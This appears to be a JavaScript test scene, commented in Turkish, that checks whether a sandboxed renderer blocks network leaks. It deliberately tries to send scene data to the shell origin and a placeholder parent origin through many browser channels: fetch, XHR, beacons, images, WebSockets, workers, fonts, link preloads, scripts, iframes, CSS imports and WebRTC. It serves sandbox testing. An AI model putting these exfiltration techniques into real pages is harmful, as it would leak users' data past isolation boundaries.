// Kötü sahne: ağ sızıntısı. Yükleme anında ve ilk karede, kabuk kökenine (/sizinti/...) ve ebeveyn kökenine
// (__UST__/sizinti/...) her yoldan istek dener. Beklenen: hiçbir istek iki sunucuya da ulaşmaz.
// Bir deneme gerçekten başarılı olursa (yanıt geldi / yüklendi) n artar ve karede kırmızı şerit genişler.
var n = 0;
function dene(f) { try { f(); } catch (e) { /* engellendi */ } }
function hedefler(tur, ek) {
  return ['/sizinti/' + tur + ek, '__UST__/sizinti/' + tur + ek];
}
function sizdir(an, veri) {
  var ek = '?an=' + an + '&d=' + encodeURIComponent(veri || '');
  hedefler('fetch', ek).forEach(function (u) { dene(function () { fetch(u, { mode: 'no-cors' }).then(function () { n++; }, function () {}); }); });
  hedefler('xhr', ek).forEach(function (u) { dene(function () { var x = new XMLHttpRequest(); x.onload = function () { n++; }; x.open('GET', u); x.send(); }); });
  hedefler('beacon', ek).forEach(function (u) { dene(function () { if (navigator.sendBeacon(u, 'x')) n += 0; }); });
  hedefler('img', ek).forEach(function (u) { dene(function () { var i = new Image(); i.onload = function () { n++; }; i.src = u; }); });
  hedefler('es', ek).forEach(function (u) { dene(function () { var s = new EventSource(u); s.onopen = function () { n++; }; }); });
  dene(function () { var w = new WebSocket('ws://' + location.host + '/sizinti/ws' + ek); w.onopen = function () { n++; }; });
  dene(function () { var w = new WebSocket('__UST__'.replace(/^http/, 'ws') + '/sizinti/ws' + ek); w.onopen = function () { n++; }; });
  hedefler('worker', ek).forEach(function (u) { dene(function () { var w = new Worker(u); w.onmessage = function () { n++; }; }); });
  hedefler('font', ek).forEach(function (u) { dene(function () { new FontFace('k', 'url(' + u + ')').load().then(function () { n++; }, function () {}); }); });
  var d = null, bas = null;
  dene(function () { d = document; bas = d.head || d.documentElement; });  // gölgeliyse sonraki denemeler tek tek düşer
  [['prefetch', 'link-prefetch'], ['preload', 'link-preload'], ['stylesheet', 'link-css'], ['dns-prefetch', 'link-dns'], ['preconnect', 'link-pre']].forEach(function (r) {
    hedefler(r[1], ek).forEach(function (u) { dene(function () { var l = d.createElement('link'); l.rel = r[0]; l.as = 'fetch'; l.href = u; l.onload = function () { n++; }; bas.appendChild(l); }); });
  });
  hedefler('script', ek).forEach(function (u) { dene(function () { var s = d.createElement('script'); s.src = u; s.onload = function () { n++; }; bas.appendChild(s); }); });
  hedefler('iframe', ek).forEach(function (u) { dene(function () { var f = d.createElement('iframe'); f.src = u; bas.appendChild(f); }); });
  hedefler('css', ek).forEach(function (u) {
    dene(function () { var s = d.createElement('style'); s.textContent = '@import url(' + u + '-imp); html{background:url(' + u + '-bg)}'; bas.appendChild(s); });
  });
  dene(function () {
    var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:__STUN__' }] });
    pc.createDataChannel('s');
    pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }).catch(function () {});
  });
}
sizdir('yukle', '');
var ilk = true;
sahne(function (c, t, y) {
  if (ilk) { ilk = false; dene(function () { sizdir('kare', JSON.stringify(y.veri)); }); }
  c.fillStyle = '#ff0000';
  if (n > 0) c.fillRect(0, 0, n, 1);
});
